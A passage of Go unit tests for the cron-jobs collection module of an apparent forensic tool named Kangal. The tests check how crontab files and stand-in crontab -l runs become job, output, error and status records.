		AccessControlFiles: []string{filepath.Join(dir, "etc/cron.allow"), filepath.Join(dir, "etc/cron.deny")},
	}
}

// cronStatus returns the one collection_status record, which must be the last
// record.
func cronStatus(t *testing.T, recs []types.Record) types.Record {
	t.Helper()
	var statuses []int
	for i, r := range recs {
		if r.Data["record_kind"] == "collection_status" {
			statuses = append(statuses, i)
		}
	}
	if len(statuses) != 1 {
		t.Fatalf("collection_status records = %d, want exactly 1", len(statuses))
	}
	if statuses[0] != len(recs)-1 {
		t.Fatalf("collection_status is record %d of %d, want it last", statuses[0]+1, len(recs))
	}
	if err := statustest.Validate(recs); err != nil {
		t.Errorf("status record: %v", err)
	}
	return recs[statuses[0]]
}

func cronErrors(recs []types.Record) []types.Record {
	return cronRecordsOfKind(recs, collection.ErrorRecordKind)
}

func cronRecordsOfKind(recs []types.Record, kind string) []types.Record {
	var out []types.Record
	for _, r := range recs {
		if r.Data["record_kind"] == kind {
			out = append(out, r)
		}
	}
	return out
}

func checkCronCounters(t *testing.T, status types.Record, want map[string]any) {
	t.Helper()
	for k, v := range want {
		if got := status.Data[k]; got != v {
			t.Errorf("status %s = %v (%T), want %v (%T)", k, got, got, v, v)
		}
	}
}

func TestCronStreamEmitsCollectionStatus(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username),
		"0 7 * * * /usr/local/bin/run.sh\n# 0 8 * * * /usr/local/bin/old.sh\n")
	writeFile(t, filepath.Join(dir, "etc/cron.allow"), username+"\n")
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return "0 7 * * * /usr/local/bin/run.sh\n*/5 * * * * /opt/runtime-only.sh\n", "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"termination":                      "completed",
		"partial":                          false,
		"records_emitted":                  len(recs) - 1,
		"files_emitted":                    2, // user tab + cron.allow
		"jobs_emitted":                     3, // active, commented-out, command-only
		"crontab_commands_attempted_count": 1,
		"crontab_commands_succeeded_count": 1,
		"crontab_commands_empty_count":     0,
		"crontab_command_errors":           0,
		"artifacts_excluded":               3, // etc/crontab, etc/cron.d, cron.deny
		"read_errors":                      0,
		"scan_unparsed_count":              0,
		"error_records_emitted":            0,
	})
	if _, ok := status.Data["source_errors"]; ok {
		t.Errorf("source_errors = %v, want absent", status.Data["source_errors"])
	}
	if status.Module != cronModuleName || status.Hostname == "" || status.Collected.IsZero() || !status.EventTime.Equal(status.Collected) {
		t.Errorf("status envelope = module %q host %q collected %v event %v", status.Module, status.Hostname, status.Collected, status.EventTime)
	}
}

func TestCronStreamMissingSourcesAreNotErrors(t *testing.T) {
	dir := t.TempDir()
	setCronTargets(t, cronFixtureTargets(dir))

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	if errs := cronErrors(recs); len(errs) != 0 {
		t.Fatalf("collection_error records = %v, want none for absent sources", errs)
	}
	checkCronCounters(t, cronStatus(t, recs), map[string]any{
		"termination":        "completed",
		"partial":            false,
		"records_emitted":    0,
		"artifacts_excluded": 5,
	})
}

func TestCronStreamUnreadableDirectoryEmitsCollectionError(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read a mode 000 directory")
	}
	dir := t.TempDir()
	tabs := filepath.Join(dir, "user_tabs")
	writeFile(t, filepath.Join(tabs, "alice"), "0 7 * * * /opt/a.sh\n")
	if err := os.Chmod(tabs, 0o000); err != nil {
		t.Fatalf("chmod: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(tabs, 0o755) })
	setCronTargets(t, cronFixtureTargets(dir))

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	errs := cronErrors(recs)
	if len(errs) != 1 {
		t.Fatalf("collection_error records = %d, want 1", len(errs))
	}
	e := errs[0]
	if e.Data["source_type"] != string(cronSourceUserTab) {
		t.Errorf("collection_error source_type = %v, want %s", e.Data["source_type"], cronSourceUserTab)
	}
	if e.Data["source"] != tabs || e.Data["path"] != tabs || e.SourcePath != tabs {
		t.Errorf("collection_error source/path/SourcePath = %v/%v/%q, want %s/%s/%s",
			e.Data["source"], e.Data["path"], e.SourcePath, tabs, tabs, tabs)
	}
	errText, _ := e.Data["error"].(string)
	if !strings.HasPrefix(errText, "read_dir: ") || !strings.Contains(errText, "permission denied") {
		t.Errorf("error = %q, want the permission error text", errText)
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"termination":           "completed",
		"partial":               true,
		"error_records_emitted": 1,
		"artifacts_excluded":    4,
	})
	sourceErrors, _ := status.Data["source_errors"].(map[string]string)
	if sourceErrors[tabs] != errText {
		t.Errorf("source_errors = %v, want %s: %q", status.Data["source_errors"], tabs, errText)
	}
}

func TestCronStreamCrontabFailureWithoutTabFileEmitsCollectionError(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	if os.Geteuid() == 0 {
		// Root runs crontab -u only for tab owners, so it needs a tab file.
		// Kangal must not read it: crontab -l is then the only evidence.
		// A normal user runs crontab -l without one.
		unreadableCronTab(t, dir, username)
	}
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return "", "crontab -l (test)", errors.New("exit status 1: crontab: tmp/crontab.x: Operation not permitted")
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	errs := cronErrors(recs)
	if len(errs) != 1 {
		t.Fatalf("collection_error records = %d, want 1", len(errs))
	}
	e := errs[0]
	want := "crontab -l (test): exit status 1: crontab: tmp/crontab.x: Operation not permitted"
	if e.Data["source"] != "crontab" || e.Data["error"] != want {
		t.Errorf("collection_error data = %v", e.Data)
	}
	// The record names the account whose crontab -l failed (R10).
	if e.Username != username || e.Data["username"] != username || e.Data["source_type"] != string(cronSourceCrontabCommand) {
		t.Errorf("collection_error username = %q, data = %v, want %s and source_type %s", e.Username, e.Data, username, cronSourceCrontabCommand)
	}
	if _, ok := e.Data["path"]; ok {
		t.Errorf("command collection_error has path %v, want none", e.Data["path"])
	}
	if outputs := cronRecordsOfKind(recs, cronKindOutput); len(outputs) != 0 {
		t.Errorf("crontab_output records = %d, want none for a run with no output", len(outputs))
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"termination":                      "completed",
		"partial":                          true,
		"crontab_commands_attempted_count": 1,
		"crontab_command_errors":           1,
		"error_records_emitted":            1,
	})
	sourceErrors, _ := status.Data["source_errors"].(map[string]string)
	if sourceErrors["crontab"] != want {
		t.Errorf("source_errors = %v", status.Data["source_errors"])
	}
}

// A user without a crontab is an absent source: crontab -l exits 1 with
// "crontab: no crontab for <user>". The seam runs a stand-in, never crontab.
func TestCronStreamNoCrontabIsNotAnError(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	prev := crontabCommand
	crontabCommand = func(ctx context.Context, _ []string) *exec.Cmd {
		return exec.CommandContext(ctx, "/bin/sh", "-c", `echo "crontab: no crontab for `+username+`" >&2; exit 1`)
	}
	t.Cleanup(func() { crontabCommand = prev })

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	if errs := cronErrors(recs); len(errs) != 0 {
		t.Fatalf("collection_error records = %v, want none for no crontab", errs)
	}
	checkCronCounters(t, cronStatus(t, recs), map[string]any{
		"termination":                      "completed",
		"partial":                          false,
		"crontab_commands_attempted_count": 1,
		"crontab_commands_empty_count":     1,
		"crontab_command_errors":           0,
	})
	// The file record keeps crontab_command_error as before.
	var jobErr string
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindJob {
			jobErr, _ = r.Data["crontab_command_error"].(string)
		}
	}
	if !strings.Contains(jobErr, "no crontab for "+username) {
		t.Errorf("crontab_command_error = %q, want the no crontab text", jobErr)
	}
}

func TestCronRunnerMarksNoCrontab(t *testing.T) {
	prev := crontabCommand
	t.Cleanup(func() { crontabCommand = prev })
	for _, tc := range []struct {
		name   string
		script string
		want   bool
	}{
		{"no crontab", `echo "crontab: no crontab for alice" >&2; exit 1`, true},
		{"other failure", `echo "crontab: Operation not permitted" >&2; exit 1`, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			crontabCommand = func(ctx context.Context, _ []string) *exec.Cmd {
				return exec.CommandContext(ctx, "/bin/sh", "-c", tc.script)
			}
			_, err := defaultCrontabRunner(t.Context(), "")
			if err == nil {
				t.Fatal("defaultCrontabRunner: nil error, want a failure")
			}
			if got := isCronNoCrontab(err); got != tc.want {
				t.Errorf("isCronNoCrontab(%q) = %v, want %v", err, got, tc.want)
			}
		})
	}
}

// A run cancelled during crontab -l attempts its status record, and the sink
// rejects it as the production sink does once the context is done (OUT-4).
func TestCronStreamCancelledMidCommand(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	ctx, cancel := context.WithCancelCause(t.Context())
	defer cancel(nil)
	cause := errors.New("analyst stopped the run")
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		cancel(cause)
		return "", "crontab -l (test)", context.Canceled
	})
	var seen []types.Record
	sink := func(rec types.Record) error {
		seen = append(seen, rec)
		if ctx.Err() != nil {
			return ctx.Err()
		}
		return nil
	}

	err := cronJobsModule{}.Stream(ctx, newTestCollectionRun(cronJobsModule{}), sink)
	if !errors.Is(err, cause) {
		t.Fatalf("Stream error = %v, want the cancellation cause", err)
	}
	status := cronStatus(t, seen)
	if errs := cronErrors(seen); len(errs) != 0 {
		t.Errorf("collection_error records = %v, want none for a cancelled command", errs)
	}
	checkCronCounters(t, status, map[string]any{
		"termination":                      "cancelled",
		"partial":                          true,
		"crontab_commands_attempted_count": 1,
		"crontab_commands_succeeded_count": 0,
		"crontab_commands_empty_count":     0,
		"crontab_command_errors":           0,
	})
	if status.EventTimeDesc != "collection_time (status record)" {
		t.Errorf("status EventTimeDesc = %q, want %q", status.EventTimeDesc, "collection_time (status record)")
	}
}

// After the sink rejects a record, Kangal calls it no more and emits no
// status record (OUT-4).
func TestCronStreamSinkFailure(t *testing.T) {
	sinkErr := errors.New("sink full")
	for _, tc := range []struct {
		name       string
		crontabErr bool
		rejectKind string // the record kind the sink rejects; "" rejects the first record
		wantKind   string // the kind of the rejected record
		wantCalls  int    // 0: any number
	}{
		{name: "file record", wantKind: cronKindFile, wantCalls: 1},
		{name: "collection_error", crontabErr: true, wantKind: collection.ErrorRecordKind, wantCalls: 1},
		{name: "status record", rejectKind: collection.StatusRecordKind, wantKind: collection.StatusRecordKind},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			username := reconcileUser(t)
			if tc.crontabErr {
				// crontab -l is the only evidence only when Kangal did not
				// read the tab file.
				unreadableCronTab(t, dir, username)
			} else {
				writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
			}
			setCronTargets(t, cronFixtureTargets(dir))
			withCrontabRunner(t, func(context.Context, string) (string, string, error) {
				return "", "crontab -l (test)", errors.New("exit status 1: crontab: Operation not permitted")
			})
			var calls []types.Record
			var rejected *types.Record
			sink := func(rec types.Record) error {
				if rejected != nil {
					t.Errorf("sink called again after it failed, with %v", rec.Data["record_kind"])
				}
				calls = append(calls, rec)
				if tc.rejectKind == "" || rec.Data["record_kind"] == tc.rejectKind {
					rejected = &rec
					return sinkErr
				}
				return nil
			}
			mod := cronJobsModule{crontabDisabled: !tc.crontabErr}
			err := mod.Stream(t.Context(), newTestCollectionRun(mod), sink)
			if !errors.Is(err, sinkErr) {
				t.Fatalf("Stream error = %v, want the sink error", err)
			}
			if rejected == nil || rejected.Data["record_kind"] != tc.wantKind {
				t.Fatalf("rejected record = %v, want kind %s", rejected, tc.wantKind)
			}
			if tc.wantCalls != 0 && len(calls) != tc.wantCalls {
				t.Errorf("sink calls = %d, want %d", len(calls), tc.wantCalls)
			}
			if tc.wantKind == collection.ErrorRecordKind && rejected.EventTimeDesc != collection.ErrorEventTimeDesc {
				t.Errorf("error EventTimeDesc = %q", rejected.EventTimeDesc)
			}
		})
	}
}

// Linked paths to one directory give one collection_error, under the first
// configured path (macOS: /var/at/tabs and /usr/lib/cron/tabs link to
// /private/var/at/tabs).
func TestCronStreamLinkedUnreadableDirectoryGivesOneError(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read a mode 000 directory")
	}
	dir := t.TempDir()
	tabsDir := filepath.Join(dir, "private/var/at/tabs")
	writeFile(t, filepath.Join(tabsDir, "alice"), "0 7 * * * /opt/a.sh\n")
	linkOne := filepath.Join(dir, "var-at-tabs")
	linkTwo := filepath.Join(dir, "usr-lib-cron-tabs")
	for _, link := range []string{linkOne, linkTwo} {
		if err := os.Symlink(tabsDir, link); err != nil {
			t.Fatalf("symlink: %v", err)
		}
	}
	missing := filepath.Join(dir, "missing-jobs")
	if err := os.Chmod(tabsDir, 0o000); err != nil {
		t.Fatalf("chmod: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(tabsDir, 0o755) })
	setCronTargets(t, cronTargets{
		UserTabDirs: []string{linkOne, tabsDir, linkTwo},
		SystemPaths: []string{missing, missing},
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	errs := cronErrors(recs)
	if len(errs) != 1 {
		t.Fatalf("collection_error records = %d, want 1 for one linked directory", len(errs))
	}
	if errs[0].Data["path"] != linkOne || errs[0].Data["source"] != linkOne {
		t.Errorf("collection_error path/source = %v/%v, want the first configured path %s", errs[0].Data["path"], errs[0].Data["source"], linkOne)
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"error_records_emitted": 1,
		"artifacts_excluded":    1, // one absent path, configured twice
	})
	if sourceErrors, _ := status.Data["source_errors"].(map[string]string); len(sourceErrors) != 1 {
		t.Errorf("source_errors = %v, want one entry", status.Data["source_errors"])
	}
}

// A crontab -l output that Kangal cannot read to the end keeps the full
// output in its crontab_output record with scan_error, and the status record
// counts it in scan_unparsed_count (R4). Records from the parsed part carry
// scan_error. No collection_error: the command did not fail.
func TestCronStreamCrontabOutputScanError(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	// The tab file makes root run crontab -u for this username too.
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 9 * * * /opt/late.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	out := "0 7 * * * /opt/a.sh\n0 9 * * * /opt/late.sh\n"
	// The reader fails after the first line of the output.
	readErr := errors.New("read failed")
	prevReader := cronContentReader
	cronContentReader = func(content string) io.Reader {
		if content == out {
			return io.MultiReader(strings.NewReader("0 7 * * * /opt/a.sh\n"), iotest.ErrReader(readErr))
		}
		return prevReader(content)
	}
	t.Cleanup(func() { cronContentReader = prevReader })
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return out, "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	if errs := cronErrors(recs); len(errs) != 0 {
		t.Fatalf("collection_error records = %d, want none", len(errs))
	}
	outputs := cronRecordsOfKind(recs, cronKindOutput)
	if len(outputs) != 1 {
		t.Fatalf("crontab_output records = %d, want 1", len(outputs))
	}
	o := outputs[0]
	if o.Data["crontab_command_invocation"] != "crontab -l (test)" || o.Data["username"] != username ||
		o.Data["scan_error"] != readErr.Error() {
		t.Errorf("crontab_output data keys = %v", slices.Sorted(maps.Keys(o.Data)))
	}
	checkCronOutputFields(t, o.Data, out)

	var commandOnly, fileJob *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] != cronKindJob {
			continue
		}
		switch r.Data["source_type"] {
		case string(cronSourceCommandOnly):
			commandOnly = &recs[i]
		case string(cronSourceUserTab):
			fileJob = &recs[i]
		}
	}
	if commandOnly == nil || commandOnly.Data["scan_error"] != readErr.Error() || commandOnly.Data["evidence_partial"] != true {
		t.Errorf("command-only record from the parsed part: %v, want scan_error and evidence_partial", commandOnly)
	}
	if fileJob == nil || fileJob.Data["source_mismatch_reason"] != "crontab -l output incomplete; no matching entry in the parsed part" {
		t.Errorf("file job after the stop point: %v, want the incomplete-output reason", fileJob)
	}
	checkCronCounters(t, cronStatus(t, recs), map[string]any{
		"partial":                          true,
		"crontab_commands_succeeded_count": 1,
		"crontab_command_errors":           0,
		"scan_unparsed_count":              1,
		"error_records_emitted":            0,
		"crontab_outputs_emitted":          1,
	})
}

// checkCronOutputFields checks the OUT-6 form of the full crontab -l output.
func checkCronOutputFields(t *testing.T, data map[string]any, out string) {
	t.Helper()
	if data["command_output_base64"] != base64.StdEncoding.EncodeToString([]byte(out)) {
		t.Errorf("command_output_base64 does not hold the full output (%d bytes)", len(out))
	}
	if data["command_output_sha1"] != sha1Sum([]byte(out)) || data["command_output_original_length"] != len(out) {
		t.Errorf("command_output_sha1/original_length = %v/%v, want %s/%d",
			data["command_output_sha1"], data["command_output_original_length"], sha1Sum([]byte(out)), len(out))
	}
	raw, hasRaw := data["command_output_raw"]
	if utf8.ValidString(out) != hasRaw || (hasRaw && raw != out) {
		t.Errorf("command_output_raw present = %v, want %v and equal to the output", hasRaw, utf8.ValidString(out))
	}
}

// Each crontab -l run that returns output gives one crontab_output record
// with the full output.
func TestCronStreamCrontabOutputRecord(t *testing.T) {
	for _, tc := range []struct{ name, out string }{
		{"text", "SHELL=/bin/zsh\n0 7 * * * /opt/a.sh\n"},
		{"invalid UTF-8", "0 7 * * * /opt/\xff.sh\n"},
		{"empty", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			username := reconcileUser(t)
			writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
			setCronTargets(t, cronFixtureTargets(dir))
			withCrontabRunner(t, func(context.Context, string) (string, string, error) {
				return tc.out, "crontab -l (test)", nil
			})

			recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
			if err != nil {
				t.Fatalf("Stream: %v", err)
			}
			var outputs []types.Record
			for _, r := range recs {
				if r.Data["record_kind"] == "crontab_output" {
					outputs = append(outputs, r)
				}
			}
			if len(outputs) != 1 {
				t.Fatalf("crontab_output records = %d, want 1", len(outputs))
			}
			o := outputs[0]
			if o.Data["username"] != username || o.Username != username || o.Data["crontab_command_invocation"] != "crontab -l (test)" ||
				o.Data["source_type"] != "crontab_command" || o.EventTimeDesc != "collection_time (crontab -l output has no source timestamp)" {
				t.Errorf("crontab_output = %v (Username %q, EventTimeDesc %q)", o.Data, o.Username, o.EventTimeDesc)
			}
			checkCronOutputFields(t, o.Data, tc.out)
			checkCronCounters(t, cronStatus(t, recs), map[string]any{"crontab_outputs_emitted": 1})
		})
	}
}

// The runner keeps the full stderr of a failed crontab -l.
func TestCronRunnerKeepsFullStderr(t *testing.T) {
	prev := crontabCommand
	t.Cleanup(func() { crontabCommand = prev })
	crontabCommand = func(ctx context.Context, _ []string) *exec.Cmd {
		return exec.CommandContext(ctx, "/bin/sh", "-c", `head -c 40000 /dev/zero | tr "\000" e >&2; echo END >&2; exit 2`)
	}
	_, err := defaultCrontabRunner(t.Context(), "")
	if err == nil {
		t.Fatal("defaultCrontabRunner: nil error, want a failure")
	}
	if want := strings.Repeat("e", 40000) + "END"; !strings.HasSuffix(err.Error(), want) {
		t.Errorf("error text has %d bytes, want the full 40003-byte stderr at its end", len(err.Error()))
	}
}

// A crontab -l run that times out says so in its error.
func TestCronRunnerTimeoutCause(t *testing.T) {
	prevCmd, prevTimeout := crontabCommand, cronCrontabTimeout
	t.Cleanup(func() { crontabCommand, cronCrontabTimeout = prevCmd, prevTimeout })
	cronCrontabTimeout = 50 * time.Millisecond
	crontabCommand = func(ctx context.Context, _ []string) *exec.Cmd {
		return exec.CommandContext(ctx, "/bin/sleep", "5")
	}
	_, err := defaultCrontabRunner(t.Context(), "")
	if !errors.Is(err, context.DeadlineExceeded) || !strings.Contains(fmt.Sprint(err), "timed out after 50ms") {
		t.Errorf("error = %v, want context.DeadlineExceeded and \"timed out after 50ms\"", err)
	}
}

// A failed account lookup still runs crontab -l, labels the records with the
// uid fallback name, and gives one collection_error (OUT-7).
func TestCronStreamAccountLookupFailure(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root runs crontab -u for each tab owner; it does not look up its own account")
	}
	fallback := fmt.Sprintf("uid:%d", os.Getuid())
	for _, tc := range []struct {
		name    string
		lookup  func() (*user.User, error)
		wantErr string
	}{
		{name: "lookup error", lookup: func() (*user.User, error) { return nil, errors.New("no account database") }, wantErr: "no account database"},
		{name: "empty username", lookup: func() (*user.User, error) { return &user.User{}, nil }, wantErr: "account database returned an empty user name"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			setCronTargets(t, cronFixtureTargets(dir))
			withCronCurrentUser(t, tc.lookup)
			var requested []string
			withCrontabRunner(t, func(_ context.Context, username string) (string, string, error) {
				requested = append(requested, username)
				return "0 7 * * * /opt/a.sh\n", "crontab -l (test)", nil
			})

			recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
			if err != nil {
				t.Fatalf("Stream: %v", err)
			}
			if !slices.Equal(requested, []string{fallback}) {
				t.Errorf("crontab -l users = %q, want [%s]", requested, fallback)
			}
			lookupErrs := cronErrors(recs)
			if len(lookupErrs) != 1 {
				t.Fatalf("collection_error records = %d, want 1", len(lookupErrs))
			}
			lookupErr := lookupErrs[0]
			wantText := fmt.Sprintf("lookup: uid %d, fallback name %q: %s", os.Getuid(), fallback, tc.wantErr)
			if lookupErr.Data["source_type"] != string(cronSourceAccountLookup) || lookupErr.Data["uid"] != os.Getuid() || lookupErr.Data["fallback_name"] != fallback {
				t.Errorf("account lookup collection_error data = %v, want source_type, uid and fallback_name", lookupErr.Data)
			}
			if lookupErr.Data["source"] != "user.Current" || lookupErr.Data["error"] != wantText {
				t.Errorf("account lookup collection_error data = %v, want error %q", lookupErr.Data, wantText)
			}
			status := cronStatus(t, recs)
			checkCronCounters(t, status, map[string]any{"partial": true, "termination": "completed"})
			if sourceErrors, _ := status.Data["source_errors"].(map[string]string); sourceErrors["user.Current"] != wantText {
				t.Errorf("source_errors = %v", status.Data["source_errors"])
			}
		})
	}
}

// A system crontab file that links to a username tab keeps its own file record.
// Linked paths of one source type still give one record.
func TestCronStreamLinkedFileKeepsEachSource(t *testing.T) {
	dir := t.TempDir()
	tab := filepath.Join(dir, "user_tabs", "alice")
	writeFile(t, tab, "0 7 * * * /opt/a.sh\n")
	if err := os.MkdirAll(filepath.Join(dir, "etc/cron.d"), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.Symlink(tab, filepath.Join(dir, "etc/cron.d/alice")); err != nil {
		t.Fatalf("symlink: %v", err)
	}
	tabsLink := filepath.Join(dir, "tabs-link")
	if err := os.Symlink(filepath.Join(dir, "user_tabs"), tabsLink); err != nil {
		t.Fatalf("symlink: %v", err)
	}
	targets := cronFixtureTargets(dir)
	targets.UserTabDirs = append(targets.UserTabDirs, tabsLink)
	setCronTargets(t, targets)

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	got := map[string]int{}
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindFile {
			sourceType, _ := r.Data["source_type"].(string)
			got[sourceType]++
		}
	}
	if got[string(cronSourceUserTab)] != 1 || got[string(cronSourceSystemCrontab)] != 1 {
		t.Errorf("file records by source_type = %v, want one user_tab and one system_crontab", got)
	}
}

// /usr/lib/cron/jobs is the at(1) spool, which at_jobs collects. cron_jobs
// must not read it.
func TestCronDefaultTargetsLeaveAtSpool(t *testing.T) {
	v := reflect.ValueOf(cronTargetsResolver())
	for i := range v.NumField() {
		for _, p := range v.Field(i).Interface().([]string) {
			if p == "/usr/lib/cron/jobs" || strings.HasSuffix(p, "/at/jobs") {
				t.Errorf("cron_jobs target %s = %s, want no at(1) spool path", v.Type().Field(i).Name, p)
			}
		}
	}
}

// A link inside one source keeps a record under its own name: each name is a
// separate tab or crontab for cron.
func TestCronStreamLinkInsideOneSource(t *testing.T) {
	dir := t.TempDir()
	tabs := filepath.Join(dir, "user_tabs")
	writeFile(t, filepath.Join(tabs, "alice"), "0 7 * * * /opt/a.sh\n")
	if err := os.Symlink(filepath.Join(tabs, "alice"), filepath.Join(tabs, "bob")); err != nil {
		t.Fatalf("symlink: %v", err)
	}
	writeFile(t, filepath.Join(dir, "etc/crontab"), "0 8 * * * root /opt/b.sh\n")
	if err := os.MkdirAll(filepath.Join(dir, "etc/cron.d"), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.Symlink(filepath.Join(dir, "etc/crontab"), filepath.Join(dir, "etc/cron.d/x")); err != nil {
		t.Fatalf("symlink: %v", err)
	}
	setCronTargets(t, cronFixtureTargets(dir))

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	var paths []string
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindFile {
			path, _ := r.Data["path"].(string)
			paths = append(paths, strings.TrimPrefix(path, dir+"/"))
		}
	}
	slices.Sort(paths)
	want := []string{"etc/cron.d/x", "etc/crontab", "user_tabs/alice", "user_tabs/bob"}
	if !slices.Equal(paths, want) {
		t.Errorf("file record paths = %q, want %q", paths, want)
	}
}

// Identical lines in crontab -l output are all kept: each one matches one
// file job or gives one command-only record.
func TestCronStreamDuplicateCrontabLines(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return "0 7 * * * /opt/a.sh\n0 7 * * * /opt/a.sh\n0 7 * * * /opt/a.sh\n", "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	var matched int
	var commandOnlyLines []int
	for _, r := range recs {
		if r.Data["record_kind"] != cronKindJob {
			continue
		}
		switch r.Data["source_type"] {
		case string(cronSourceUserTab):
			if r.Data["seen_in_crontab_cmd"] == true {
				matched++
			}
		case string(cronSourceCommandOnly):
			lineNumber, _ := r.Data["line_number"].(int)
			commandOnlyLines = append(commandOnlyLines, lineNumber)
		}
	}
	slices.Sort(commandOnlyLines)
	if matched != 1 || !slices.Equal(commandOnlyLines, []int{2, 3}) {
		t.Errorf("matched file jobs = %d, command-only lines = %v; want 1 and [2 3]", matched, commandOnlyLines)
	}
}

// A line longer than any buffer does not stop parsing: the job after it still
// gives a record, in a tab file and in crontab -l output.
func TestCronStreamLongLineThenJob(t *testing.T) {
	long := "# " + strings.Repeat("x", 5<<20) + "\n"
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), long+"0 7 * * * /opt/file-job.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return long + "0 9 * * * /opt/command-job.sh\n", "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	got := map[string]bool{}
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindJob {
			command, _ := r.Data["command"].(string)
			got[command] = true
		}
		if _, ok := r.Data["scan_error"]; ok {
			t.Errorf("%v record has scan_error %v, want none", r.Data["record_kind"], r.Data["scan_error"])
		}
	}
	if !got["/opt/file-job.sh"] || !got["/opt/command-job.sh"] {
		t.Errorf("job commands = %v, want both jobs after the long line", got)
	}
	if errs := cronErrors(recs); len(errs) != 0 {
		t.Errorf("collection_error records = %d, want none", len(errs))
	}
}

func TestCronParseAccessControlLongLine(t *testing.T) {
	users, err := parseAccessControlUsers("# " + strings.Repeat("x", 5<<20) + "\nalice\n")
	if err != nil || !slices.Equal(users, []string{"alice"}) {
		t.Errorf("parseAccessControlUsers = %v, %v; want [alice], nil", users, err)
	}
}

// withCrontabScript runs a /bin/sh script instead of crontab for one test and
// returns a pointer to the last command, so tests can check its settings.
func withCrontabScript(t *testing.T, script string) **exec.Cmd {
	t.Helper()
	prev := crontabCommand
	var last *exec.Cmd
	crontabCommand = func(ctx context.Context, _ []string) *exec.Cmd {
		last = exec.CommandContext(ctx, "/bin/sh", "-c", script)
		return last
	}
	t.Cleanup(func() { crontabCommand = prev })
	return &last
}

// checkCronStderrFields checks the OUT-6 form of the full crontab -l stderr.
func checkCronStderrFields(t *testing.T, data map[string]any, stderr string) {
	t.Helper()
	if data["command_stderr_base64"] != base64.StdEncoding.EncodeToString([]byte(stderr)) ||
		data["command_stderr_sha1"] != sha1Sum([]byte(stderr)) || data["command_stderr_original_length"] != len(stderr) {
		t.Errorf("command_stderr base64/sha1/original_length = %v/%v/%v, want the full %q",
